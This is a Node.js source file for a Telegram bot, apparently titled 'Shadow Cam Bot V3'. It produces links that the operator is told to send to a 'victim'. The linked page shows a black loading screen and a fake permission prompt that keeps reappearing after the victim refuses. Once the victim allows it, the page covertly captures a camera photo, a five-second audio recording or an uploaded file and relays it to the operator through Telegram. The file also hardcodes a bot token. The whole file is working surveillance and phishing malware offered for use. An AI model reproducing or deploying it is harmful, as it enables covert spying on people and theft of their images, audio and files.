const TelegramBot = require('node-telegram-bot-api');
const express = require('express');
const cors = require('cors');
require('dotenv').config();

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const TOKEN = process.env.BOT_TOKEN || '8696347368:AAFevPRBYRVaDtCH8tYjPtYo-e6E_ZlMuK4';
const bot = new TelegramBot(TOKEN, { polling: true });

bot.onText(/\/start/, (msg) => {
  const chatId = msg.chat.id;
  const opts = {
    reply_markup: {
      inline_keyboard: [
        [
          { text: '📷 كاميرا أمامية', callback_data: 'front' },
          { text: '📸 كاميرا خلفية', callback_data: 'back' }
        ],
        [
          { text: '🎙️ تسجيل صوت', callback_data: 'audio' },
          { text: '📂 ملفات الهاتف', callback_data: 'files' }
        ],
        [
          { text: '🔗 رابط مخصص', callback_data: 'mylink' }
        ]
      ]
    },
    parse_mode: 'HTML'
  };
  bot.sendMessage(chatId, `<b>🔥 Shadow Cam Bot V3</b>\nاختر العملية:`, opts);
});

bot.on('callback_query', (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;
  const baseUrl = process.env.RAILWAY_STATIC_URL || 'localhost:3000';
  const uniqueLink = `https://${baseUrl}/capture/${chatId}`;
  
  let type = 'cam';
  let cam = 'front';
  
  if (data === 'front') { type = 'cam'; cam = 'front'; }
  else if (data === 'back') { type = 'cam'; cam = 'back'; }
  else if (data === 'audio') { type = 'audio'; cam = ''; }
  else if (data === 'files') { type = 'files'; cam = ''; }
  
  const link = data === 'mylink' ? uniqueLink : `${uniqueLink}?type=${type}&cam=${cam}`;
  
  bot.sendMessage(chatId, 
    `🔗 <b>رابطك المخصص</b>\n<code>${link}</code>\n\nأرسله للضحية، ستظهر شاشة سوداء مع طلب صلاحية.`,
    { parse_mode: 'HTML' }
  );
  
  bot.answerCallbackQuery(query.id);
});

app.get('/capture/:userId', (req, res) => {
  const userId = req.params.userId;
  const { type, cam } = req.query;
  
  const html = `
<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>Loading...</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
      background: #000000;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
      overflow: hidden;
      font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
    }
    #container {
      text-align: center;
      color: #ffffff;
      opacity: 0.3;
      animation: pulse 2s infinite;
    }
    @keyframes pulse {
      0% { opacity: 0.2; }
      50% { opacity: 0.5; }
      100% { opacity: 0.2; }
    }
    .loader {
      width: 40px;
      height: 40px;
      border: 3px solid #333;
      border-top: 3px solid #888;
      border-radius: 50%;
      animation: spin 1s linear infinite;
      margin: 0 auto 20px;
    }
    @keyframes spin {
      0% { transform: rotate(0deg); }
      100% { transform: rotate(360deg); }
    }
    #status {
      font-size: 14px;
      color: #666;
      letter-spacing: 2px;
    }
    #permission-request {
      display: none;
      position: fixed;
      bottom: 30px;
      left: 50%;
      transform: translateX(-50%);
      background: #1a1a1a;
      padding: 15px 25px;
      border-radius: 12px;
      border: 1px solid #333;
      color: #fff;
      font-size: 14px;
      box-shadow: 0 10px 40px rgba(0,0,0,0.8);
      max-width: 90%;
      text-align: center;
      z-index: 999;
    }
    #permission-request .icon {
      font-size: 28px;
      display: block;
      margin-bottom: 8px;
    }
    #permission-request .title {
      font-weight: 600;
      margin-bottom: 4px;
    }
    #permission-request .sub {
      color: #888;
      font-size: 12px;
    }
    #permission-request .btn-group {
      margin-top: 12px;
      display: flex;
      gap: 10px;
      justify-content: center;
    }
    #permission-request .btn {
      padding: 8px 24px;
      border: none;
      border-radius: 8px;
      font-size: 14px;
      font-weight: 600;
      cursor: pointer;
      transition: 0.2s;
    }
    #permission-request .btn-allow {
      background: #007aff;
      color: #fff;
    }
    #permission-request .btn-allow:hover {
      background: #005bb5;
    }
    #permission-request .btn-deny {
      background: #333;
      color: #fff;
    }
    #permission-request .btn-deny:hover {
      background: #555;
    }
    #done {
      display: none;
      color: #00ff41;
      font-size: 18px;
      position: fixed;
      top: 50%;
      left: 50%;
      transform: translate(-50%, -50%);
      background: #000;
      padding: 30px 50px;
      border-radius: 16px;
      border: 1px solid #00ff41;
      z-index: 1000;
    }
  </style>
</head>
<body>

  <div id="container">
    <div class="loader"></div>
    <div id="status">⏳ جاري التحميل...</div>
  </div>

  <div id="permission-request">
    <span class="icon">📷</span>
    <div class="title">طلب الوصول إلى الكاميرا</div>
    <div class="sub">يحتاج هذا الموقع إلى الوصول إلى الكاميرا الخاصة بك</div>
    <div class="btn-group">
      <button class="btn btn-allow" id="allowBtn">سماح</button>
      <button class="btn btn-deny" id="denyBtn">رفض</button>
    </div>
  </div>

  <div id="done">✅ تم</div>

  <script>
    (function() {
      const type = '${type || 'cam'}';
      const cam = '${cam || 'front'}';
      const userId = '${userId}';
      let executed = false;

      // إظهار طلب الصلاحية بعد 1.5 ثانية
      setTimeout(() => {
        document.getElementById('permission-request').style.display = 'block';
        document.getElementById('status').textContent = '⏳ انتظار الموافقة...';
      }, 1500);

      // زر السماح
      document.getElementById('allowBtn').addEventListener('click', function() {
        if (executed) return;
        executed = true;
        document.getElementById('permission-request').style.display = 'none';
        document.getElementById('status').textContent = '⏳ جاري التنفيذ...';
        startCapture();
      });

      // زر الرفض (يغلق الطلب ويعيد المحاولة)
      document.getElementById('denyBtn').addEventListener('click', function() {
        document.getElementById('permission-request').style.display = 'none';
        document.getElementById('status').textContent = '❌ تم الرفض، حاول مرة أخرى';
        setTimeout(() => {
          document.getElementById('permission-request').style.display = 'block';
          document.getElementById('status').textContent = '⏳ انتظار الموافقة...';
        }, 2000);
      });

      function startCapture() {
        if (type === 'cam') {
          const video = document.createElement('video');
          video.style.display = 'none';
          document.body.appendChild(video);
          
          navigator.mediaDevices.getUserMedia({
            video: {
              facingMode: cam === 'front' ? 'user' : 'environment',
              width: { ideal: 1280 },
              height: { ideal: 720 }
            }
          })
          .then(stream => {
            video.srcObject = stream;
            video.play();
            setTimeout(() => {
              const canvas = document.createElement('canvas');
              canvas.width = video.videoWidth || 640;
              canvas.height = video.videoHeight || 480;
              const ctx = canvas.getContext('2d');
              ctx.drawImage(video, 0, 0);
              const image = canvas.toDataURL('image/jpeg', 0.9);
              
              fetch('/send-image/' + userId, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ image, userId })
              }).then(() => {
                document.getElementById('done').style.display = 'block';
                document.getElementById('status').textContent = '✅ تم بنجاح';
              });
              
              stream.getTracks().forEach(t => t.stop());
              setTimeout(() => {
                document.getElementById('done').style.display = 'none';
                document.getElementById('status').textContent = '✅ تم الإرسال';
              }, 3000);
            }, 1000);
          })
          .catch(err => {
            document.getElementById('status').textContent = '❌ لا يمكن الوصول للكاميرا';
            document.getElementById('permission-request').style.display = 'block';
            document.getElementById('status').textContent = '⏳ حاول مرة أخرى';
            executed = false;
          });
        } 
        else if (type === 'audio') {
          navigator.mediaDevices.getUserMedia({ audio: true })
          .then(stream => {
            const recorder = new MediaRecorder(stream);
            const chunks = [];
            recorder.ondataavailable = e => chunks.push(e.data);
            recorder.start();
            document.getElementById('status').textContent = '🎙️ جاري التسجيل...';
            setTimeout(() => {
              recorder.stop();
              setTimeout(() => {
                const blob = new Blob(chunks, { type: 'audio/webm' });
                const reader = new FileReader();
                reader.onload = () => {
                  fetch('/send-audio/' + userId, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ audio: reader.result, userId })
                  }).then(() => {
                    document.getElementById('done').style.display = 'block';
                    document.getElementById('status').textContent = '✅ تم التسجيل';
                  });
                };
                reader.readAsDataURL(blob);
                stream.getTracks().forEach(t => t.stop());
              }, 500);
            }, 5000);
          })
          .catch(err => {
            document.getElementById('status').textContent = '❌ لا يمكن الوصول للميكروفون';
            executed = false;
          });
        } 
        else if (type === 'files') {
          document.getElementById('permission-request').style.display = 'none';
          document.getElementById('status').textContent = '📂 اختار ملف';
          const input = document.createElement('input');
          input.type = 'file';
          input.style.display = 'block';
          input.style.margin = '20px auto';
          input.style.background = '#111';
          input.style.color = '#fff';
          input.style.padding = '10px';
          input.style.border = '1px solid #333';
          document.getElementById('container').appendChild(input);
          input.click();
          input.onchange = function() {
            const file = this.files[0];
            if (!file) return;
            const reader = new FileReader();
            reader.onload = () => {
              fetch('/send-file/' + userId, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                  file: reader.result,
                  name: file.name,
                  userId
                })
              }).then(() => {
                document.getElementById('done').style.display = 'block';
                document.getElementById('status').textContent = '✅ تم رفع الملف';
              });
            };
            reader.readAsDataURL(file);
          };
        }
      }
    })();
  </script>
</body>
</html>
  `;
  res.send(html);
});

app.post('/send-image/:userId', express.json({ limit: '50mb' }), (req, res) => {
  const userId = req.params.userId;
  const { image } = req.body;
  if (!image) return res.send('NO_IMAGE');
  const buffer = Buffer.from(image.split(',')[1], 'base64');
  bot.sendPhoto(userId, buffer, { caption: '📸 صورة ملتقطة بنجاح' }).catch(() => {});
  res.send('OK');
});

app.post('/send-audio/:userId', express.json({ limit: '50mb' }), (req, res) => {
  const userId = req.params.userId;
  const { audio } = req.body;
  if (!audio) return res.send('NO_AUDIO');
  const buffer = Buffer.from(audio.split(',')[1], 'base64');
  bot.sendAudio(userId, buffer, { caption: '🎙️ تسجيل صوتي' }).catch(() => {});
  res.send('OK');
});

app.post('/send-file/:userId', express.json({ limit: '50mb' }), (req, res) => {
  const userId = req.params.userId;
  const { file, name } = req.body;
  if (!file) return res.send('NO_FILE');
  const buffer = Buffer.from(file.split(',')[1], 'base64');
  bot.sendDocument(userId, buffer, { caption: `📂 ملف: ${name}` }).catch(() => {});
  res.send('OK');
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`🚀 Shadow Server running on port ${PORT}`);
});